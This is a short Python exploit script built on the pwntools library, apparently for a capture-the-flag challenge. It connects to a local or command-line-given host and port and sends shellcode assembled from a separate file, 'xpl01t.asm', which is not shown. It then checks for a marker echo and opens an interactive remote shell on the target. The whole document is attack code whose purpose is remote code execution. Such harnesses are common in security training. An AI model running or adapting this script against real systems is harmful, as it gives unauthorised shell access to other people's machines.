#!/usr/bin/env python3

from pwn import *
from assembler import assemble

context.clear(arch='amd64', os='linux')

def start():
  global io
  io = remote('localhost', 31337) if args.LOCAL else remote(sys.argv[1], int(sys.argv[2]))

def stop():
  global io
  io.close()

def xpl01t():
  start() 

  code = assemble(open("xpl01t.asm", "r").read())

  pause()
  io.send(code)
  io.sendline(b'echo s41nt0l3xus')
  io.recvuntil(b's41nt0l3xus\n')
  io.interactive()
  exit()

if __name__ == '__main__':
  xpl01t()
